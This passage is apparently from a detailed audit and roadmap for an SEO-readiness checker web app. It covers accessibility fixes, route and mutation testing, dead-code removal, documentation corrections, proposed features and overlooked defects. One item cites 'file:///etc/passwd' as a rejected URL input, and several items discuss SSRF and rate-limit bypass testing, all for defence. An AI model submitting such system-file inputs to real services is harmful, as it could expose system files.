**Why it matters:** `history.ts:65` matches on hostname, so scanning `example.com/pricing` (80) then `example.com/blog` (60) renders "▼ 20 since last scan" for a page never scanned before. Any multi-page site triggers this on the second scan, and it is exactly the kind of number a user acts on. `history.ts:47` never deduplicates, so opening a bookmarked report link four times fills the eight-row Recent scans list with four identical entries.

**Files:** `frontend/src/lib/history.ts`

**Shape:** match `previousScoreFor` on normalised origin plus pathname, returning `null` when no prior scan of that exact page exists. In `recordScan`, drop any existing entry for the same `finalUrl` before prepending.

**Done when:** unit tests (T29) cover: two different paths on one host yield `null`; two scans of the same path yield the earlier score; recording the same `finalUrl` twice leaves one entry.

---

### T26. Accessibility of the result flow

**Why it matters:** four separate defects that together make the report unusable without a mouse. `App.tsx:124` announces the spinner and then empties the live region, so a screen reader user hears nothing when the report arrives and has no signal it succeeded, what the score is, or that the page changed. `ScanForm.tsx:51` disables the focused submit button mid-scan, so browsers blur it to `<body>` and nothing ever restores focus (grep for `focus(` across `frontend/src` returns nothing outside the CSS rule). `ReportView.tsx:87` swallows a Clipboard API rejection, so on plain http the "Copy link" label never changes and the user pastes whatever was on the clipboard before; the link also hardcodes `origin + '/'` and breaks under a sub-path deployment. `ReportView.tsx:296` tells the user "Every check in this view passed" at the exact moment they filtered to `passed` and found nothing, and `ReportView.tsx:261` prints a section headed "All checks" that silently contains only whatever the (hidden, `no-print`) filter left.

**Files:** `frontend/src/App.tsx`, `frontend/src/components/ScanForm.tsx`, `frontend/src/components/ReportView.tsx`, `frontend/src/components/BatchPanel.tsx`

**Shape:** render a persistent status line inside the live region on success ("Scan complete. example.com scored 74 out of 100, 6 issues found."), and add the same to BatchPanel's results table. Keep the submit button enabled with `aria-busy`, or give the report container `tabIndex={-1}` and focus it when `report` goes from null to set. Set an error state in the clipboard catch and render a selectable read-only input as fallback; build the link from `origin + pathname`. Branch the empty-list copy on the active filter. Force `filter='all'` and `category='all'` for the print render via a `beforeprint` handler, or print the active filter as a visible sub-heading.

**Done when:** keyboard walkthrough from URL field to report content without passing through the header; screen reader announces the score; the empty state reads correctly for each of the three filters; printing with the default `issues` filter produces the full list.

---

## Block D: tests and tooling

### T27. Make `server.ts` testable and cover the routes

**Why it matters:** `server.ts:203` calls `app.listen` at module scope, so `export { app }` at line 217 reads like a supertest hook but opens a real socket on 3001 and never exits. There are no route tests at all: changing `MAX_BATCH_URLS` from 10 to 1000, or inverting the guard at `server.ts:135`, or breaking the SPA regex at `server.ts:185` so every `/api/*` request returns `index.html`, all leave `npm test` at 88/88.

This task is a prerequisite for proving T3, T6, T22 and T24.

**Files:** `backend/src/server.ts` (split into `app.ts` plus a thin `server.ts` entrypoint), new `backend/src/app.test.ts`, `backend/package.json`, `Dockerfile`, `.claude/launch.json`

**Done when:** `app.ts` constructs and exports the app with no side effects, `server.ts` does nothing but `listen` and wire the signal handlers, and `app.test.ts` covers: empty url, non-http scheme, batch of 0, batch of 11, batch containing non-strings, `/api/checks` total equals `Object.keys(CHECK_DEFS).length`, the 404 JSON shape, the forged-XFF rate-limit case from T3, and the 400/413 cases from T6.

**Also in scope, since they are the same file:** the SPA fallback answers 200 `text/html` for `/assets/nope.js` and for `/api`, which silently breaks font revalidation after a redeploy and violates the documented JSON contract; restrict it to navigation requests and exclude paths with a file extension and the `/api` namespace, and match the `no-cache` header `express.static` sets on `index.html`. And `server.ts:177` tests `/\/assets\//` against a Windows path, so the immutable cache header never fires under the committed `.claude/launch.json` prod profile; use `/[\\/]assets[\\/]/`.

---

### T28. Make the existing suite capable of failing

**Why it matters:** three separate holes make 88/88 meaningless as a regression signal. Deleting `performanceChecks` from `CHECK_MODULES` (`seoScanner.ts:30`) drops the report from 59 checks to 54 and the suite stays green. The `summary counts match the check list` test at `analyze.test.ts:111` asserts `passed + warnings + failed + info === total` and `total === checks.length`, which holds no matter how wrong the bucketing is; setting `passed: checks.length` and the rest to 0 still passes. And `GOOD_HTML` currently scores 99 against an `assert.ok(report.score >= 85)` bound, which is 14 points of slack, enough to absorb three weight-5 checks regressing to fail. Verified by mutation: forcing `title`, `description` and `h1` to always fail left the suite at 88/88.

Also: `backend/tsconfig.json:20` excludes `**/*.test.ts` and the runner uses `tsx`, so test files are never type-checked by any command in the repo.

**Files:** `backend/src/checks/analyze.test.ts`, new `backend/tsconfig.test.json`, `backend/package.json`

**Done when:** `analyze.test.ts` asserts `report.checks.length === Object.keys(CHECK_DEFS).length` and loops the catalog ids asserting each appears in `report.checks`; the summary test asserts each bucket against an independently computed count and pins `GOOD_HTML`'s summary with `assert.deepEqual`; the score bound tightens to `>= 97`. `tsconfig.test.json` extends the base with no test exclude, and `npm test` runs `tsc --noEmit -p tsconfig.test.json` first. Proof: re-run each of the three mutations above and confirm the suite now fails.

**Behaviour coverage:** 29 of the 59 catalog checks have no assertion, and `social.ts` and `performance.ts` have zero assertions on their output. Every task in Block B above specifies its own tests, which closes most of this; add table-driven cases for the `performance.ts` thresholds (999/1000/2500 ms, 299/300/800 KB, 1499/1500/3000 elements) to finish it.

---

### T29. Decide the frontend test story

**Why it matters:** `frontend/package.json` declares jest, jest-environment-jsdom, @types/jest and three testing-library packages with no test script, no config and no test files, so every `npm ci` and the Docker build stage at `Dockerfile:8` pays for jsdom for nothing, `npm audit` attributes advisories to that unused tree, and `README.md:139-143` presents `npm test` as the project's test command while it covers zero frontend code. `IMPROVEMENT_PLAN.md:68` claims the Jest setup was replaced.

**Files:** `frontend/package.json`, `package.json`, new `frontend/vitest.config.ts` and `frontend/src/lib/*.test.ts`

**Recommendation:** add Vitest rather than delete, because `export.ts`, `history.ts` and `api.ts` are pure, easily tested modules that carry T7, T25 and T22, and a CSV writer that stops escaping quotes would otherwise ship undetected. Remove the six jest packages either way.

**Done when:** `"test": "vitest run"` in `frontend/package.json`, wired into the root `test` script, with the T7 and T25 assertions as its first suite, and zero jest packages in the lockfile.

---

## Block E: dead code

Cheap, and each one removes a way for the next person to be misled.

### T30. Backend dead exports and stub type states

`CHECK_IDS` (`catalog.ts:402`) looks like the source of the "59 checks" figure quoted in `index.html:74` and `README.md:45`, but the shipped count is computed independently at `server.ts:89`. `runChecks` and `EMPTY_SITE_RESOURCES` are single-file helpers that do not need `export`. `SeoScanner.clearCache()` (`seoScanner.ts:131`) has no admin route, no signal handler and no test hook, so an operator who has fixed their site has no way to flush a stale report short of waiting out the TTL or restarting. `SiteResources.faviconFallback` (`context.ts:9`) documents a null state for an optimisation that was never implemented, so every scan of every URL fires a `/favicon.ico` probe even when the head declares an icon that `technical.ts:104` will match first.

**Done when:** `CHECK_IDS` is deleted (after T28 uses `Object.keys(CHECK_DEFS)` directly), the two `export` keywords are dropped, `clearCache` is either wired into the `SIGTERM`/`SIGINT` block or deleted along with `TtlCache.clear()`, and `faviconFallback` either narrows to `boolean` with a corrected comment or the skip-optimisation is actually implemented. `export { app }` is resolved by T27. Proof: `npm run build` and `npm test` clean, plus a grep showing no remaining references.

### T31. Frontend dead exports, props and tokens

`bandColor` (`ui.tsx:38`) is imported nowhere and duplicates `scoreColor`'s ramp keyed off `RatingBand`, so the two can drift silently. `Logo`'s `withWordmark` (`Logo.tsx:3`) is never passed and its false branch is unreachable, because the wordmark is actually hidden by the `hidden sm:inline` breakpoint at `Logo.tsx:37`, which is a second mechanism for the same intent. `ScoreRing`'s `size` (`ui.tsx:66`) is never passed, so the `: 8` stroke and `: 24` font-size arms cannot execute, while `HistoryPanel.tsx:34-39` and `BatchPanel.tsx:165-173` each hand-roll their own bordered score badge. `--primary-light` (`index.css:17`) is used by nothing and its dark value `#14532d` is a near-black green, so anyone reaching for `bg-primary-light` expecting a pale tint gets a trap.

**Done when:** either each is removed (and `STATUS_STYLES` loses its `export`, since only `StatusBadge` in the same file uses it), or it is genuinely used: `ScoreRing size={40}` replacing the two ad-hoc badges is the better outcome and also fixes the `react-refresh/only-export-components` lint failure in T33. Proof: `npm run lint` exits 0.

### T32. Resolve `backend/.env`

`backend/.env` and `backend/.env.example` are read by nothing: there is no dotenv import anywhere and `tsx` does not load `.env`. Setting `PORT=4000` silently does nothing, and setting `NODE_ENV=production` fails to enable static frontend serving, so a deployer following the file gets `{"success":false,"error":"Route not found"}` for every non-API path while `/health` still reports healthy.

**Done when:** either the `dev` and `start` scripts gain `--env-file=.env` (Node 20.6+, and the repo already requires >= 20), or both files are deleted and `README.md`/`QUICKSTART.md` state that `PORT` and `NODE_ENV` come from the shell or the platform, which is what `render.yaml` and `Dockerfile:17` already do. Note that the root `.env.production` is tracked in git and referenced by `.claude/launch.json`, so whichever way this goes, keep those two consistent.

---

## Block F: documentation truth

### T33. One pass over every claim in the docs

Each of these was verified false against the current tree:

- `README.md:122` says all endpoints return a `{ success, ... }` envelope; `/health` returns a bare object, and the bundled client at `frontend/src/lib/api.ts:24` branches on exactly that field, so a healthy service reads as a failure.
- `README.md:83` and `ApiDocs.tsx:45-46` document 60 scans and 10 batches but not the third limiter at `server.ts:71` (200 requests per 15 minutes across all of `/api`), which 429s a team behind one NAT after an afternoon of using the Fix Guide.
- `README.md:135` says 400 means "rejected before any request went out"; a redirect-hop SSRF rejection also returns 400 after a real outbound request.
- `README.md:78` says oversized pages "stop reading after 5 MB"; they are rejected with a 502, which `README.md:136` attributes to the target site.
- `TEST_RESULTS.md:46` says lint passes; `npm run lint` exits 1 on three `react-refresh/only-export-components` warnings under `--max-warnings 0` (T31 fixes the cause).
- `TEST_RESULTS.md:22` claims "the full GEO and AEO set"; `extractable-blocks` and `citations` have no assertions, and `TEST_RESULTS.md:16` claims the summary assertion catches silent failures when it is tautological (T28 fixes both).
- `frontend/public/llms.txt:9` tells AI assistants "Nothing is stored on the server" while full reports including title and meta description sit in a shared 200-entry cache for five minutes.
- `ApiDocs.tsx:64` shows a sample summary whose counts sum to 58 against a stated total of 59.
- `package.json:3` says 1.0.0 in all three workspaces while `server.ts:15`, `/health`, the User-Agent and every doc say 2.0.0.
- `IMPROVEMENT_PLAN.md:68` says the Jest setup was replaced (T29).
- The scheme-specific rejection message documented in ApiDocs is unreachable: `file:///etc/passwd` becomes `https://file:///etc/passwd` and the user is told "Hostname is not a public domain" (fixed in T2, so update the doc alongside).

**Done when:** each line above is corrected, the three `package.json` versions are bumped to 2.0.0 and `APP_VERSION` is derived from `package.json` so it cannot drift again, and a doc test in `scoring.test.ts` style asserts the ApiDocs sample summary is internally consistent.

### T34. Generate `robots.txt` and `sitemap.xml` from `VITE_SITE_URL`

`README.md:118` and `frontend/.env:1-2` say `VITE_SITE_URL` fills the sitemap URLs. It does not: `index.html` gets templated at build time, but `frontend/public/sitemap.xml:4` and `frontend/public/robots.txt` are copied verbatim and keep pointing at `seo-readiness-checker.onrender.com`. A deployer on their own domain serves a sitemap containing only cross-domain URLs, which Search Console rejects outright, and advertises a cross-domain `Sitemap:` line. Ironic for an SEO tool, and it is the exact configuration key documented as covering the case it does not cover.

**Files:** `frontend/vite.config.ts`, `frontend/public/robots.txt`, `frontend/public/sitemap.xml`, `README.md`, `frontend/.env`

**Done when:** a small Vite plugin (or a prebuild script) writes both files from `VITE_SITE_URL`, and a build with `VITE_SITE_URL=https://audit.example` produces `frontend/dist/sitemap.xml` and `frontend/dist/robots.txt` containing only that host. If templating is rejected, the fallback is to correct the README and the `.env` comment and add an explicit hand-edit step, but generating them is barely more work.

---

## Suggested sequencing

Four branches, each independently shippable:

1. **Ship and secure** (T1, T2, T3, T4, T5, T6, T7, T8). T1 first because it is ten minutes and nothing is live without it.
2. **Truthful checks** (T9, T10, T11, T12, T13, T14, T15, T16, T17, T18, T19, T20, T21). T27 and T28 land alongside this branch because most of these fixes are only provable with tests. T17 deserves its own sub-branch.
3. **Frontend** (T22, T23, T24, T25, T26, T29).
4. **Cleanup and docs** (T30, T31, T32, T33, T34).

---

# Feature expansion

Constraints applied: no paid service, no API key, no database, no headless browser, no user accounts. Everything below runs on the existing Node process, cheerio, and the browser's `localStorage`.

### F1. Paste-HTML and paste-URL-plus-HTML scan mode

**What:** a second input mode where the user pastes raw HTML (or drops an `.html` file) plus the URL it was served from, and gets the identical report with no network fetch.

**Why it is worth it:** it is the largest unlock available for the least code, because `analyzePage(input: ContextInput)` at `seoScanner.ts:40` already does exactly this and is already the function every test calls. Today the SSRF guard correctly refuses `localhost`, `*.local`, staging behind a VPN, and anything on a private network, which is precisely where a developer wants to check their work *before* deploying. It also sidesteps the whole class of "the site rate-limited our scanner" failures, and it gives the tool a story for authenticated pages: view source, paste, scan.

**Shape:** `POST /api/analyze` with `{ html, url }`, size-capped at the same 2 MB as T5, no semaphore slot needed since there is no outbound fetch, `site` set to `EMPTY_SITE_RESOURCES` with the new `unavailable` outcome from T11 so the robots/sitemap/llms checks honestly report "not evaluated" rather than "absent". Frontend: a tab or a toggle on `ScanForm`, with a textarea and a URL field. Optionally accept a pasted `robots.txt` too.

**Files:** `backend/src/server.ts` (new route), `backend/src/services/seoScanner.ts` (export a thin wrapper), `frontend/src/components/ScanForm.tsx` or a new `PasteScan.tsx`, `frontend/src/lib/api.ts`, `frontend/src/components/ApiDocs.tsx`.

---

### F2. Copy-paste-ready fix snippets

**What:** next to each failing check, a "Copy the fix" button that produces the actual markup to paste: a `<title>` at the right length using the page's H1, a `<meta name="description">` skeleton at 150 characters, a complete Open Graph and Twitter Card block populated from what the page already has, a JSON-LD `Organization` and `WebSite` block, the `Sitemap:` line for robots.txt, an `llms.txt` starter derived from the page's headings, and the `hreflang` block in the correct shape.

**Why it is worth it:** the report currently ends at advice. `CHECK_DEFS[id].fix` is prose ("Add a title tag..."), and the gap between reading that and having correct markup in your `<head>` is where most users stop. This turns a diagnosis into a deliverable, and it is a pure function of data the report already holds: `report.checks`, `report.details`, and the page title, H1 and hostname.

**Shape:** a `snippetFor(check, report): string | null` module on the frontend, plus an optional `snippet` template field on `CheckDefinition` for the ones that need no page data. Render inside `CheckRow` and in the Priority fixes list, with a copy button that reuses the clipboard fallback from T26. No backend change strictly required, though putting the templates in `catalog.ts` keeps them in one place and exposes them through `/api/checks`.

**Files:** new `frontend/src/lib/snippets.ts`, `frontend/src/components/ReportView.tsx`, optionally `backend/src/checks/catalog.ts` and `frontend/src/components/ChecksLibrary.tsx`.

---

### F3. Sitemap-driven batch

**What:** enter a domain, the backend fetches its `robots.txt` and `sitemap.xml` (following one level of `sitemapindex`), and returns the URL list with counts and `lastmod` dates. The user picks up to 10 and runs the existing batch.

**Why it is worth it:** the batch feature today requires the user to already have a list of URLs, which is the hard part. This is also the natural home for sitemap *validation*, which no check currently performs: malformed XML, missing `lastmod`, `<loc>` values on a different host than the sitemap (the exact bug T34 fixes in this repo's own sitemap), entries above the 50,000 or 50 MB limits, and URLs that robots.txt disallows. That last cross-check is genuinely useful and nothing else on the free tier does it well. `mockups/19-sitemap-analyzer.html` already sketches the UI.

**Shape:** new `backend/src/services/sitemapReader.ts` using the existing `safeProbe` (which already has SSRF protection, a 6s timeout and a 200 KB cap, though the cap wants raising for this path). Parse with cheerio in XML mode. New `GET /api/sitemap?url=` behind `apiLimiter`. Frontend: a "Load from sitemap" button on `BatchPanel` that fills the textarea, plus a validation panel.

**Files:** new `backend/src/services/sitemapReader.ts` and `backend/src/services/sitemapReader.test.ts`, `backend/src/server.ts`, `frontend/src/components/BatchPanel.tsx`, `frontend/src/lib/api.ts`.

**Note:** raise the probe byte cap for sitemaps specifically, and count this against the scan-wide budget from T4.

---

### F4. Compare two reports side by side

**What:** pick two entries from history, or two rows from a batch, and see a two-column diff: score delta per category, and every check whose status differs, grouped into fixed, broken, and unchanged.

**Why it is worth it:** the two questions a user actually has are "did my fix work" and "how do I compare to a competitor", and neither is answerable today. It needs no new backend at all: `SeoReport` objects are already complete and the check ids are stable, so the diff is a `Map` join on `check.id`. `mockups/15-score-comparison.html` exists.

**Shape:** store the full last report per `finalUrl` in `localStorage` (bounded, say 5 entries, with a byte guard since reports will be much smaller after T5), or just diff two batch results in memory. A `diffReports(a, b)` pure function plus a `ComparePanel` component and a `?view=compare` route.

**Files:** new `frontend/src/lib/diff.ts` and `frontend/src/components/ComparePanel.tsx`, `frontend/src/lib/history.ts`, `frontend/src/App.tsx`, `frontend/src/components/Header.tsx`.

---

### F5. Score trend from local history

**What:** a sparkline per site in `HistoryPanel`, and a small chart on the report showing that site's last N scores over time.

**Why it is worth it:** `history.ts` already stores `score`, `scannedAt`, `failed` and `warnings` for 40 entries, so the data is sitting there unused and the panel shows only a flat list. Once T25 dedupes by exact URL, a per-URL series falls out for free. It is inline SVG, no dependency, and it makes the tool feel like something you come back to.

**Shape:** group entries by normalised URL, render a `<polyline>` sparkline. Reuse `scoreColor` from `ui.tsx`.

**Files:** `frontend/src/lib/history.ts`, `frontend/src/components/HistoryPanel.tsx`, `frontend/src/components/ui.tsx`.

---

### F6. Self-contained HTML report export

**What:** a fourth export button producing one `.html` file with the full report, inline CSS, no external references, printable and emailable.

**Why it is worth it:** CSV is for spreadsheets and JSON is for machines; the artefact a consultant actually hands a client is a document. Print-to-PDF exists but depends on the browser dialog and is currently broken in dark mode (T23). A standalone file is shareable without the tool being reachable, which matters for a free service on a free plan.

**Shape:** a template function over `SeoReport` producing a string, reusing the existing `download()` helper in `export.ts`. Escape everything: page-derived strings go through an HTML escaper, which is the same discipline T7 applies to CSV, and the report contains attacker-controlled text from the scanned page. Keep it under a few hundred lines by inlining a stripped copy of the light-theme tokens.

**Files:** new `frontend/src/lib/exportHtml.ts`, `frontend/src/lib/export.ts`, `frontend/src/components/ReportView.tsx`.

---

### F7. llms.txt generator

**What:** when `llms-txt` fails, offer a generated starter file built from the scanned page: title, description, the site's H2 structure as a section list, and the sitemap URL if one was found.

**Why it is worth it:** `llms-txt` is a weight-carrying GEO check that today only says "no file found". Generating a plausible first draft is a small, differentiated feature in a category (GEO/AEO tooling) where most competitors have nothing, and it fits the product's stated positioning. It is a special case of F2 but deserves its own surface.

**Files:** `frontend/src/lib/snippets.ts`, `frontend/src/components/ReportView.tsx`.

---

### F8. Multi-page site summary in batch

**What:** after a batch, roll up the checks that fail on every page (a site-wide template problem) versus those failing on one page (a content problem), with a count per check.

**Why it is worth it:** `BatchPanel.tsx:133-142` already computes a "most common failure"; extending that into a proper rollup turns the batch from ten independent reports into one site diagnosis, and site-wide template failures are the highest-value thing to tell an agency. Pure frontend arithmetic over `items`.

**Files:** `frontend/src/components/BatchPanel.tsx`, `frontend/src/lib/export.ts`.

---

### Explicitly excluded, and why

**Core Web Vitals, LCP, CLS, and anything Lighthouse-shaped.** Needs a headless browser to lay out and paint the page. `performance.ts` today measures HTML transfer time, byte size, DOM element count and declared image dimensions, which are proxies, and they should keep being described as proxies rather than dressed up as field data.

**JavaScript-rendered page analysis.** Same reason. The honest position is already stated at `frontend/public/llms.txt:32-35` and should stay stated: the tool analyses server-rendered HTML, and a low word count on an SPA is the same thing a crawler sees.

**Google Search Console, PageSpeed Insights, keyword volume, backlinks, rank tracking, SERP position.** All require an API key, an OAuth flow, or a paid data provider.

**Broken-link checking across a page's outbound links.** Technically possible with `safeProbe`, but a single page can carry 200 links, which means 200 outbound requests per scan from one IP. That is an abuse amplifier of exactly the kind T4 exists to prevent, and it would get the service's address blocklisted. If it is ever wanted, it belongs behind an explicit opt-in with a hard cap of about 20 links and its own semaphore, not in the default scan.

**Scheduled monitoring, alerts, saved projects, team workspaces, white-label reports.** All need persistence and accounts. `mockups/08-team-scan.html` and `mockups/18-agency-white-label.html` exist as designs, and they should stay designs until there is a database.

**Server-side scan history.** Same constraint, and it would contradict the privacy claim the product currently makes in `README.md:40` and `llms.txt:9`, which is a genuine differentiator worth keeping.

---

# What the audit missed

Nine things a careful reviewer would want checked. The first two are defects I confirmed by reading the code; the rest are worth a deliberate look.

**1. `Semaphore.run` can exceed its own limit.** `backend/src/services/cache.ts:57-69`. When a task finishes it decrements `active` and then resolves a queued waiter as a microtask. A fresh caller arriving in that window sees `active < limit`, enters, and increments; the waiter's microtask then also increments. With `MAX_CONCURRENT_SCANS = 4`, five scans can be in flight. `cache.test.ts` asserts the limiter "never exceeds its limit" but does not construct this interleaving. Folded into T4, but flagged here because the existing test gives false assurance.

**2. `decodeBody` ignores the meta charset.** `backend/src/services/urlGuard.ts:105-115` reads the charset only from the `Content-Type` header. A page served without a charset parameter but declaring `<meta charset="shift_jis">` or `windows-1251` is decoded as UTF-8, producing replacement characters throughout `bodyText`. That silently corrupts `wordCount`, `text-ratio`, `headingTexts`, the `concise-answer` value and the title shown in the report, and it will look like a different bug (thin content) than it is. Adjacent to T15, and worth the same test fixture treatment.

**3. Probe truncation can flip a robots.txt verdict.** `readCapped(..., 'truncate')` at `urlGuard.ts:120-141` cuts robots.txt at 200 KB mid-line and mid-UTF-8-character, and nothing downstream knows truncation happened. Google's own limit is 500 KB. A large robots.txt whose `Disallow: /` sits past 200 KB reads as unblocked. Also, `buffer.toString('utf8')` on a truncated buffer can produce a mangled final directive that parses as something else. Either raise the cap for robots.txt to 500 KB and record a `truncated` flag that the checks surface, or verify no realistic robots.txt reaches it.

**4. `isInternalHost` conflates public suffixes.** `context.ts:142-145` returns true when `baseHost.endsWith('.' + h)`, so a link from `example.co.uk` to anything on `co.uk` counts as internal, and a link from `foo.github.io` to `github.io` counts as internal. That skews `internal-links` (weight-carrying), `external`, and the `citations` GEO check. There is no public-suffix list and adding one is a dependency, but the `endsWith` direction that walks *up* to a shorter host is the one to reconsider.

**5. `robots.txt` is fetched from the final URL's origin.** `seoScanner.ts:90` uses `new URL(finalUrl).origin`. That is correct behaviour, but when a scan follows a cross-origin redirect the report silently mixes two hosts: the page checks describe host B while the crawlability checks describe host B's robots.txt, and `report.url` still shows what the user typed for host A. Nothing in the report says the origin changed. Worth an explicit `info` check, or at least a note in the page facts, since a redirect to a different domain is itself a finding.

**6. The frontend has no error boundary.** `frontend/src/main.tsx` and `App.tsx` have no `componentDidCatch` anywhere. A malformed report, or a `check.value` shape the renderer does not expect, blanks the whole page with only a console message. Given that `check.value` is attacker-influenced page text (and, until T5, can be megabytes long, which will hang the browser rendering it into a `<p>` at `ReportView.tsx:40`), this is worth a boundary around `ReportView` at minimum.

**7. Helmet's CSP versus the inline JSON-LD in `index.html`.** `server.ts:32` sets `scriptSrc: ["'self'"]` with no `'unsafe-inline'`, and `frontend/index.html:36-80` contains an inline `<script type="application/ld+json">` block. Browsers generally do not enforce CSP against non-executable script types, so this most likely works, but I did not verify it in a browser and a CSP violation would silently strip the site's own structured data. Load the production build and check the console for CSP reports. Ironic failure mode for an SEO tool if it does fire.

**8. No `Retry-After` on 429 responses.** All three limiters use `express-rate-limit` v6 with `standardHeaders: true`, which emits `RateLimit-Reset` but not `Retry-After`. A well-behaved API client has nothing conventional to back off on. Cheap to add, and relevant since T33 is already documenting the limits.

**9. Nobody checked what the tool scores on itself.** The most useful single regression test for a product like this: build the frontend, serve it, scan its own URL, and pin the score. It exercises the real fetch path, the real probe path, the real robots.txt and sitemap, and it would have caught T34 immediately, since the tool's own sitemap points at a domain it is not being served from. Worth adding as a manual step in `TEST_RESULTS.md` at minimum, and it makes a good smoke test after every deploy.